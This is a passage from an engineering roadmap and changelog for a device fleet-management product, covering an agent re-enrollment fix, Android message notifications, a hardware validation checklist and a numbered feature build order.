`/api/report` is unauthenticated **by design** (it is the open telemetry ingress), so
temperatures kept arriving and the machine stayed visible the whole time. Uninstalling and
reinstalling changed nothing, because the file it needed to lose was never in scope.

**The fix is that a 401 now says why.** `fleet_web.agent_auth` includes a `reason`, and the
agent throws its identity away on `unknown` and keeps it on `revoked`. Both halves are
needed: without the first, an agent cannot recover from a deletion; without the second, an
agent would re-enroll itself the moment somebody revoked it, which would make
`fleet.revoke_agent` decorative.

### Decisions

- **Only a caller holding the real token is ever told "revoked".** Every other refusal reads
  `unknown`, including a wrong token for an agent that genuinely exists. An `agent_id` is the
  non-secret half of the credential — it is printed in the audit trail — so answering
  honestly on a bad token would turn the endpoint into an oracle for which ids exist. The
  price is that a revoked agent that has *also* lost its token file re-enrolls instead of
  staying down; that machine is one an operator would re-image anyway.
- **A 401 with no reason means re-enroll**, which is what a hub older than 1.112.0 sends.
  Deploy order is hub first, then agent, but a self-updated agent can still lead its hub by
  minutes. Defaulting the other way would silently reproduce the exact bug this entry is
  about, and the cost of defaulting this way is one extra enrollment for an agent revoked on
  a hub that cannot say so.
- **Only the heartbeat acts on a 401.** The other authenticated routes answer 403/404 for
  ordinary reasons — a command that is already finished, one belonging to another machine —
  and teaching each of them to distrust the credential would turn a routine refusal into a
  fleet-wide re-enrollment.
- **The identity is cleared only if it is still the one that was refused.** The command loop
  can enroll while a heartbeat is in flight, and acting on the stale reply would discard the
  credential just paid for, in a loop.
- **The uninstaller now deletes `agent.json`** (from both the FleetHub path and the
  pre-rename one it migrates from) and keeps leaving the logs. That is the smaller half of
  the fix, but it is the half that makes "uninstall, reinstall" do what everyone already
  assumes it does, and it works against a hub that has not been updated yet.

### Rejected alternatives

- **Re-enroll on a bare 401, with no reason field.** One file instead of four, and it would
  have fixed the reported symptom. Rejected because it cannot tell a deleted agent from a
  revoked one, so it quietly deletes revocation as a control.
- **Have the hub keep the agents row and mark it deleted**, so the token stays resolvable.
  Rejected: it makes deletion not-a-deletion, and `delete_machine` exists precisely so a
  decommissioned machine leaves no rows behind. The audit trail is what remembers it.
- **Have the agent re-enroll on a timer regardless of refusals.** Rejected as an enrollment
  storm with no upper bound and no diagnosis: it would have hidden this bug rather than
  ended it.

### Not done

Nothing. The hub half shipped in 1.112.0 (which is what makes the *uninstall* path work) and
the agent half -- the in-service recovery -- in 3.37.x. An earlier version of this note said
the agent half was unreleased; `git diff 8ef40a9..HEAD -- agent/src` against the 3.37.1 cut
shows it was already in.

## ✅ Messages to the person holding the device · agent-android, unreleased

The last of #23's software phases, and the only command in the hub's catalog where a phone is
**better** than a PC rather than a smaller version of it. `show_message` has been in
`fleet.py`'s catalog and in the rules engine's action list since the rules engine shipped; the
Windows agent answers it with a desktop dialog. An Android device answered "not implemented",
which was the honest answer and the wrong one to leave standing -- a notice on a desktop waits
for somebody to come back to their desk, and the same notice on the phone in their pocket is
answered in a corridor.

Nothing on the hub changes. The command type, its parameters, its outcome vocabulary and the
follow-up routing in `rules.handle_message_result` all already exist, and the phone starts
receiving the command because its heartbeat's `commands` list is **derived from its executor
set** -- the machinery hub 1.98.0 built for exactly this. That is the payoff of capabilities
over `MIN_*_AGENT` constants stated concretely: a phone learned a command and the console
started offering it, with no hub release and no version gate anywhere.

**The full contract, or the routing strands.** The hub remembers the command id, waits for an
answer and maps the outcome onto follow-up actions. An agent that posted a notice and reported
success would leave every rule holding a message nobody ever answers, and the symptom is a rule
that silently never reaches its second half -- not an error, a branch that never fires. So the
device reports one of the hub's own outcome strings, and an outcome the platform half invents
is clamped to `failed` rather than passed through, because `handle_message_result` records an
unmapped outcome and deliberately does nothing with it.

### Rejected alternatives

- **An Activity showing a real dialog**, to match Windows. Android 10 and later refuse to let a
  background app start an activity at all; the sanctioned way round it is a full-screen-intent
  notification, and from Android 14 that intent's permission is granted only to calling and
  alarm apps. So the dialog buys a message that shows on some devices and silently does not on
  others, in exchange for looking like the other agent. A heads-up notification with two
  buttons is also simply what a phone user expects an answerable message to look like.
- **Truncating a four-button message to the three Android can draw.** Rejected: the fourth
  button's route in the hub would be one nobody can ever reach, which reads in the console as a
  configured branch that only ever times out. It comes back `failed` naming the limit instead.
  None of `rules.py`'s presets asks for four.
- **`setOngoing`, so the notice cannot be swiped away.** Rejected: `dismissed` is one of the
  hub's four non-button outcomes and rules route on it. Making dismissal impossible would
  delete a branch operators can configure, and turn those messages into timeouts an hour later.
  Somebody declining to engage is an answer.
- **Honouring `timeout_seconds: 0` as "wait forever"**, which is what the Windows executor does.
  Rejected: a waiting message holds one of the agent's concurrent command slots, so on a phone
  that is a device which shows online and accepts nothing, with nothing failing anywhere. An
  unbounded message gets an hour; a bounded one is clamped to the same range `rules.py`
  enforces. The slot count moved from 2 to 4 in the same change, because the comment justifying
  2 said nothing on this agent could occupy a slot for ten minutes and that stopped being true.
- **An i18n layer in the agent for the seven preset button labels.** Rejected: the hub's
  catalogs cover the console, and a second string table on the device is a second place for the
  words to disagree. An operator's own label is used verbatim, which is the case that matters.

**Not built, and not seen on a device.** The Core half is under test with the rest; the Android
half was type-checked against the `Mono.Android` reference assembly rather than compiled into an
APK, because the Android platform SDK downloads from `dl.google.com` and the session had no
route to it. The hardware table below carries what that leaves open.

---

## 📋 Hardware validation still owed (roadmap #23)

**Nothing in phases F.1, A, B or C has been exercised on a real device.** The work was built and
tested in software on the understanding that one hardware pass covers all of it at the end.
This is that list, so nothing is quietly skipped:

| Phase | What has to be seen on a device |
|---|---|
| **F.1** | The phone's heartbeat carries a `capabilities` block; the machine page shows `platform: android`; a fleet-wide `backup_files` is **not** queued at it |
| **F.2** | On the phone's page the Terminal, Backup, Firmware, Network and Files links and the Processes card are gone, with the sentence saying why. On a Windows PC every one of them is still there |
| **A** | *Only on a scratch device.* Factory reset, provision by QR, confirm `isDeviceOwnerApp()`, and that the agent survives a force-stop attempt. **The pilot phone carries personal data and must not be used** |
| **B** | Locate returns a fix inside 60 s; the notification naming the operator appears on the phone; an `audit_log` row records it; the foreground-service promotion is accepted (API 34 throws if it is not); a locate with location switched off comes back `unavailable` with a readable reason, not a failure |
| **C** | The fold's map renders at full height after being opened from closed (the `invalidateSize` trap); the accuracy circle is drawn; the fleet map plots and frames more than one device |
| **D** | The Installed apps fold populates; the count is plausible for the device (150-400); `system` is set on the right ones; the list survives an app being installed and uninstalled; **on an unmanaged device** the list is short, which is the expected answer without `QUERY_ALL_PACKAGES` and not a bug |
| **D policy** | Apply a blocklist to one test app and confirm the system's "paused by your organisation" dialog; confirm the console shows it as enforced from the device's OWN inventory; confirm a package that cannot be suspended comes back in `failed`; **delete the policy and confirm the app comes back** (the empty-document release valve); confirm the dead-man switch by setting a short `policy.max_age_seconds` and taking the device off the network |
| **H** | `lock_device` on the pilot: the screen locks and the console shows the row. Confirm the card is absent on a Windows PC, that a helpdesk account with `issue_commands` sees no buttons, and that a wrong typed name is refused by the API and not only by the page. **Wipe on a scratch device only**, and check both `reset_protection` answers: cleared means it can be set up again, kept means it asks for the previous account |
| **#22 self-update** | Cut a `0.2.0` of each agent and confirm each machine takes ITS OWN build: the Linux box updates from the Linux manifest, the phone from the Android one, and neither is ever offered the Windows exe. On the phone confirm the install is silent and the agent comes back on its own (ACTION_MY_PACKAGE_REPLACED) rather than sitting stopped. Confirm a device that is NOT a device owner declines rather than raising the system installer. Confirm the dashboard's outdated count is right per platform. Then break one on purpose: serve a manifest signed with the wrong key and confirm both agents refuse it |
| **show_message** | Send a notice from a rule with a Yes / No / Later preset: the heads-up banner appears with three buttons, pressing one reports that id inside a second and the console's rule history shows the follow-up firing; swiping the notice away reports `dismissed` and not a timeout; a message left alone for its timeout reports `timeout` and the notification is gone afterwards; with notifications switched off for the agent in Settings it comes back `no_session` with the reason, and NOT as a failed command |
| **E** | Grant usage access by hand and confirm the `usage_access` capability appears and the Usage fold populates; confirm a device WITHOUT it says so rather than showing zeroes; set a 5-minute budget on a test app and confirm it suspends **with the device off the network**; set a curfew ending in two minutes and confirm it lifts on its own; confirm the wrapped window by setting one that spans midnight; confirm date and time settings are locked to network time |

**Also owed, and not from #23: roadmap #16's event log query.** No longer hypothetical:
agent **3.37.0** shipped on 2026-09-22, so this is running in the field now and nothing about
it has been confirmed. On any machine that has taken the new agent, confirm that a Security subscription for 4625 returns records at all (the XPath, the
`timediff` window and the level mapping are all unexercised); that Information on Security
returns records rather than nothing, which is what the level-0 mapping exists for; that a
channel LocalSystem cannot read comes back as `error` on the report instead of costing the
whole pass; that a provider channel with a `/` in its name is queryable by that name; and that
an idle machine's empty report reaches the hub, since that report is what tells the console a
collector is alive rather than stopped.

**The agent can at least be compiled without Windows**, which is new and worth knowing before
any of the above: `apt-get install -y dotnet-sdk-10.0`, then pass
`-p:EnableWindowsTargeting=true` to `dotnet build`. It builds `net10.0-windows` on Linux and
catches every compile error, which is the whole class of mistake that used to reach `main`
untouched, since no CI builds this project. It does not let the tests RUN (the test host wants
`Microsoft.WindowsDesktop.App`), and it proves nothing about behaviour on a real machine, so
the table above stands unchanged.

**A is no longer blocked** — the pilot Galaxy A15 has been factory reset, so it can be
provisioned by QR and used for the whole table. The remaining blocker is the phone re-authorising
USB debugging, which it dropped. Wipe (phase H) is still scratch-device only.

---

## Build order

1. ~~**Permission Groups** (foundation)~~ — done, hub 1.26.0
2. ~~**#5 Deploy packages**~~ — done, hub 1.27.0 + agent 3.9.0
3. ~~**#1 Backups**~~ — done: hub DB (1.28.0), per-PC files (1.29.0 / agent 3.8.0),
   console-driven restore (1.30.0 / agent 3.9.0). Both agent halves shipped, the second
   in agent 3.10.0.
4. ~~**#8 Registered Users directory**~~ — done, hub 1.35.0 (prerequisite for #6's member picker)
5. ~~**#6 Search & pickers across the console**~~ — done, hub 1.36.0 (+ agent 3.11.0 /
   companion 2.11.0 for the new Service Tag; agent half shipped in 3.13.0)
6. ~~**#2 Remote view & control**~~ — done, hub 1.40.0 (built ahead of #4 at the user's
   request; agent half shipped in 3.13.0; TURN server in `turn/`, installer-provisioned
   and managed from Settings → Remote Control)
7. ~~**#4 Active Directory**~~ — done: OIDC/Entra login (1.44.0), directory-group →
   permission-group mapping (1.49.0), on-prem LDAP computer sync + the `ad_ou`
   machine-scope mode (1.50.0). Never run against a real DC — see the note above.
8. ~~**#7 Localization**~~ — done, hub 1.56.0. Engine, catalogs and shared chrome in
   1.51.0; both open parameters resolved (in-house JSON string table; per-user preference
   over a fleet default). Every page converted by 1.56.0, including the settings
   `REGISTRY` and the other **server-supplied UI text** (capability labels, detection
   kinds, destination kinds, path tokens): the English moves into `en.json`, the web layer
   resolves it in the caller's language via `i18n.current()`, and `tests/test_i18n.py`
   asserts catalog coverage so a vocabulary entry added without words fails a test instead
   of captioning a page with its own key. 1.56.0 also fixed the browser-language fallback,
   which had been unreachable since the feature shipped.
9. ~~**#9 BIOS settings + firmware management**~~ — done. Fills in the `update_bios`
   stub that has been queued-but-unimplemented since the signing removal, and adds the
   settings half it never had. Its prerequisite is **done**: `manufacturer` is collected,
   stored, merged and shown as of hub 1.57.0 (+ agent 3.18.0 / companion 2.12.0), so
   vendor dispatch now has something to dispatch on. The **change-only settings inventory
   is done too** (hub 1.59.0 + agent 3.19.0): three vendor sources, a `machine_bios` table,
   a Firmware tab, and `unsupported` kept firmly distinct from `error`. **The settings
   WRITE half is done as well** (hub 1.60.0 + agent 3.20.0): `set_bios_settings` behind a
   new `manage_firmware` capability, a `bios_changes` table, an editable Firmware tab, the
   BIOS setup password in the master-key-wrapped secret store (fleet-wide with a
   per-machine override, and never in command params), and a change confirmed by
   **re-reading the attribute** rather than by assuming a reboot — so `pending_reboot` is
   the only state that ever asks for a restart. **The `update_bios` executor is done too**
   (hub 1.61.0 + agent 3.20.0): `firmware.py`, a Firmware page holding the sha256-pinned
   image library and the fleet's update history, hardware/power preconditions that refuse
   by name at both ends, one attempt per machine with no retry, and a flash confirmed by
   the **BIOS version the machine reports after its restart** rather than by the command
   result — so a staged image waits in `rebooting` for a day rather than being called
   success by an exit code. **The agent half shipped in agent 3.20.1** (3.20.0 was never
   published).
10. ~~**#10 Wake-on-LAN**~~ — done, hub 1.63.0 + agent 3.21.0. Both prerequisites were in
    place: #9's settings write turns the firmware-side enable on across a fleet, and the
    NIC inventory the hub did not collect is now a `machine_nics` table fed by a
    change-only agent reporter on the heartbeat. Delivery is **agent peer-relay** — the hub
    picks an awake machine on the sleeping one's subnet and asks *it* to broadcast — with
    the hub's own broadcast kept only as a same-subnet fallback. All four open parameters
    resolved (see the entry above); the sharpest was confirming a wake against the moment
    the packet was sent rather than against online-ness, which fails in the direction of
    looking like it worked. **The agent half shipped in agent 3.21.0.**
11. **#11 Desktop & mobile app** — hub half done, hub 1.69.0: device tokens at the one
    `login_required` seam, RFC 8252 loopback pairing, a Devices tab, and a Download Client
    page driven by a signed manifest. The Flutter client in `app/` analyzes clean and its
    48 tests pass — including a signature-verifying update check and the pairing rejections
    — and **the Windows binary is built, signed and published as client 1.0.0**, which it
    was not when this line was first written. It launches; it has still never talked to a
    hub, which is now the outstanding item rather than the build.
    `release_client.py` automates that release the way `--sign-agent` does the agent's. Its prerequisite was #Foundation: a device holds a SUBSET of its owner's
    capabilities, intersected live, which is only meaningful because permission groups
    exist.
12. ~~**#12 Processes on the machine Overview**~~ — done, hub 1.70.0; refreshed at 1.71.0.
    Added after the numbered board was cleared, because "what is eating this PC?" turned out
    to be the one helpdesk question the console could not answer without opening a SYSTEM
    shell. It reuses two existing seams rather than adding a channel: the heartbeat carries
    the list (gated on a watch, so an unwatched fleet pays nothing) and the ordinary command
    queue carries the two verbs that change the machine. 1.71.0 added the one thing that
    could not be reused — a dedicated 2-second watch poll, because an agent has no inbound
    port and 10-second heartbeat notification was most of what made the first list feel slow
    — and moved the actions onto a right-click menu. **The agent half shipped in agent
    3.24.0**; the card still names the version it needs, so a machine that has not updated says so
    rather than waiting forever on a reply that will never come.
13. ~~**#13 Remote file explorer**~~ — done, hub 1.88.0; **Open** at 1.89.0 (+ agent 3.34.0)
    and the verbs moved onto a right-click menu at 1.91.0. Added for the same reason as #12
    and immediately after it: the other two helpdesk calls the console could not answer
    without a SYSTEM shell were "get that file off my desktop" and "put this one on it", and
    a shell cannot do the second at all. It reuses the command queue for browsing and the
    file verbs, and the backup feature's existing hub-proxied transfer helpers (renamed
    `UploadFileAsync` / `DownloadFileAsync`, since they now have a second caller) for the
    bytes. The one new piece is the spool directory the two hops meet in, pruned by the
    retention thread that already prunes the process and live watches. **The agent half is
    shipped in agent 3.33.0**, and Open's in **agent 3.34.0** behind its own floor; the tab
    still names the version it needs, so a machine that has not updated says so instead of
    failing every click.
14. ~~**#14 Patch management**~~ — done, hub 1.92.0 + agent 3.35.0. The first item off the
    PRD v2.0 triage, and the largest real gap it found. Ordered first among the new items
    because two of the others depend on it: #17 has little to correlate without patch
    outcomes, and the PRD's stability scoring is a query over `patch_run_items` that only
    exists once patch runs do. It had no prerequisite of its own — `packages.py` was already
    the engine, and this is that engine pointed at a vendor catalogue. The one thing that
    could not be reused is the completion model: an install is confirmed by the machine
    coming back and no longer offering the update, which is `firmware.py`'s discipline rather
    than the package scheduler's exit code. **Released as agent 3.35.0** (2026-09-01), after
    hub 1.93.0 was deployed — that order matters, and it is the one that was followed: a
    3.35.0 agent talking to an older hub simply has its patch inventory ignored, which is
    harmless, but the reverse leaves the console offering a feature no machine answers. That
    release carries #21 as well; see its entry for why the two share one.
15. ~~**#15 Cross-hub machine sharing**~~ — done, hub 1.94.0. Not from the PRD; asked for
    directly. Independent of everything above, so its position was a priority call rather
    than a dependency. Its prerequisite was #Foundation and #11's device tokens: a peer hub
    holds a SUBSET of a capability set intersected live, which is only meaningful because
    permission groups exist and `apitokens.py` already built exactly that mechanism for
    devices — and this is that mechanism one level up, with a peer hub in the device's place.
    **The one item on this board with no agent half at all**, which is not a scheduling
    accident but the security argument itself: the borrowing hub never speaks to an agent, so
    there was nothing to add to one. That also makes it the first feature since #7 that is
    fully live the moment the hub is deployed, with no fifteen-minute propagation to wait on.
16. **#16 Event log mining** — **collection built and shipped, hub 1.118.0 + agent 3.37.0**;
    the collector is running in the field and no record has been confirmed arriving yet. Taken before #17, because it is
    one of the two inputs that make correlation worth doing. Its own risk was volume rather
    than mechanism, and that risk is settled three times over: the filter runs on the machine
    as one XPath per channel, identical repeats are rolled up into a count instead of a row,
    and both the retention window and a per-machine row cap existed before the first row was
    written. The rule condition over the collected counters was deliberately NOT here — it is
    a change to the rules engine, so it belongs to #17, and it shipped there in hub 1.128.0
    reading `events.summary`'s counters narrowed to one machine.
17. **#17 Alert correlation and recommended fixes** — **grouping, the causal claim, anomaly
    baselining and the wording layer shipped in hub 1.124.0**, and a bundle now carries the
    #16 events that fall inside its own window. Both dependencies landed first as planned:
    patch outcomes since 1.92.0, event counters since 1.118.0. The provider the language
    layer was gated on turned out to be #24's, so this item introduced no new plumbing after
    all. The other half of #16's hand-off followed in **hub 1.128.0** as its own change rather
    than folded in here: `event.*` variables in the rules engine, so "more than twenty failed
    logons on one machine in the window" is now a condition an operator can write. **Item
    complete.**
18. **#18 Network discovery and shadow IT** — first slice built: an ARP sweep run by a
    machine already on the subnet, and every answer classified against the NIC inventory #10
    already collects. No prerequisite, low expected yield on an MDM-driven fleet, sequenced
    late for that reason rather than for difficulty. The Intune cross-reference and a
    scheduled sweep were both left out on purpose — see the entry above.
19. **#19 Endpoint security odds and ends** — three unrelated small items; each can be pulled
    forward on its own if a need appears, and **BitLocker escrow was** (hub 1.131.0), on that
    line's own argument: it reuses the `backups.py` secret store and is the smallest genuinely
    useful thing on this list. Pulled ahead of #16–#18 because it needed none of them and
    because a fleet with no escrowed keys is losing machines today rather than later. Shadow-AI
    detection now has a real prerequisite that did not exist when this was written — #25 phase
    B's Windows software inventory — and remote session recording, the one that had a
    question attached rather than a cost, was decided by the owner and built (hub 1.142.0 +
    agent 3.43.0).
20. ~~**#20 Self-healing watchdogs**~~ — done, hub 1.127.0, with the agent half carried
    by the 3.37.1 re-cut of 2026-09-23 rather than by 3.37.0, whose release notes predate it.
    Sequenced last on the belief that it needed the rules engine to grow a second evaluation
    site; building it established that it must not, and the entry above records why. What it
    actually needed was the target grammar and the `issue_commands` gate, both of which
    already existed.
21. ~~**#21 Release channels**~~ — done, hub 1.93.0 + agent 3.35.0. Not from the PRD; asked
    for directly, and built alongside #14 rather than after it because the two shipped in one
    agent release. Its own prerequisite was nothing, but it makes every item above it safer to
    land: an agent release currently reaches every endpoint within about fifteen minutes, and
    this is what lets one go to three machines first. Note the numbering: #14 and #21 were
    developed against hub 1.92.0 and 1.93.0 respectively but share **one** agent release,
    because no build ever existed that carried patch management without channels.
22. ~~**#22 Invite links**~~ — done, hub 1.95.0, no agent release. Not from the PRD; asked
    for directly. Its prerequisite was #Foundation and nothing else: an invite grants a
    permission group, so the whole feature is a bounded, self-service way to do what an
    admin already did by typing an address into one. It is the first console route that is
    reachable without a session, which is why its entry above spends more words on what that
    page may not say than on what it does.
23. **#25 Inventory report** — no prerequisite. Its sheet is a join over tables that already
    exist and has no agent half, so it can be built the day anybody wants it, but **it does not
    ship alone**: A and B go out as one release pair, hub then one agent MINOR, built in that order
    on one branch. Its later phases are the reverse of everything above them — the hub work is
    small and the *collection* is the feature, which is why they are split by agent release
    (software in one MINOR, hardware in the next) rather than by console surface. The numbers
    are unallocated on purpose: this entry named 3.37.0 and 3.38.0 until 3.37.x shipped without
    either phase in it. Pulled forward of #16–#20 in practice: it is the only item on this
    board a helpdesk asks for by name.
    **A and the hub half of B shipped in hub 1.133.0; B's agent half is in source and waits on
    the next agent MINOR** -- see the entry's *Built* section for what is owed. "It does not
    ship alone" was kept in substance rather than letter: the hub went first, as deploy order
    requires anyway, and the Software section says *waiting for a newer agent* until the
    release lands, which is the state the plan above designed the wording for.

24. **#31 Ticketing** — **hub half in hub 1.152.0** (model, console, auto-labels,
    suggest-only AI triage, the reply route and the heartbeat marker) and **the tray built**
    (phases A and D) on the same PR; it ships as the next Windows agent MINOR after 3.44.0,
    hub first. The tray is the first process this agent keeps running in the user's session,
    and its entry spends most of its words on why that process runs as the user and not as
    SYSTEM.

> Note: this file tracked hub releases closely up to 1.40.0 and then fell behind — the
> interactive terminal, pluggable OIDC sign-in, searchable dropdowns and the standalone
> TURN installer all landed in 1.41–1.48 without a roadmap entry, since none of them was
> a numbered feature above. #4's entry has been brought up to date. #9 and #10 were the
> first new items added to this board since #7; both are now built (#9 at 1.61.0, #10 at
> 1.63.0). #5 has since grown multi-step packages (hub 1.64.0 + agent 3.22.0), which is an
> extension of a done feature rather than a new board item.
>
> **#14 through #21 came from the PRD v2.0 triage above; #14, #15, #20 and #21 are built,
> #16's collection half is built (hub 1.118.0), and #17 through #19 are not.** #14 and #21
> shipped as agent 3.35.0; **#15 needed no agent
> release** and is live with hub 1.94.0 alone. That
> section is new as of 2026-08-31 and is the first time this board has grown by more than
> one item at once; read it before the entries, because it records which PRD requirements
> were rejected and why, and several of the loudest ones were. #15 is the exception on that
> block — it is not from the PRD at all.
>
> **Of the items predating the triage, #11 is the one that is not finished.** Its hub half
> is built and tested (1.69.0), its client passes its own tests, and the Windows binary has
> since been built, signed and published as client 1.0.0 — what remains is that it has
> never talked to a hub. Everything else predating the triage is done except the
> opportunistic remainder of #3.
>
> **Waiting on an agent release again, as of hub 1.133.0:** #25 B's `SoftwareInventoryReporter`
> and the `run_script` shell refusal (Windows agent, next MINOR), and #22's streaming, patch
> inventory and process list (Linux agent) -- see *Owed locally* at the top of this file.
> Every agent half this file listed as pending BEFORE that has shipped: #5 and #1 in
> 3.9.0/3.10.0, #2 and #6 in 3.13.0, #9 in 3.20.1, #10 in 3.21.0, #12 in 3.24.0, #13 in
> 3.33.0, and #14 with #21 in 3.35.0. Those lines stayed stale for a long time because a released agent half changes
> nothing an operator can see on this page — the entry it belongs to already read done — so
> the versions above were each verified against the `agent-v<version>` tag rather than
> against the "built at" number in the entry, which is a SOURCE version and in #9's case
> names a release that was never published.

Each item above has a decided approach; only small, implementation-level parameters
remain (noted per feature) and are meant to be resolved while writing that feature's full
implementation plan — not before.
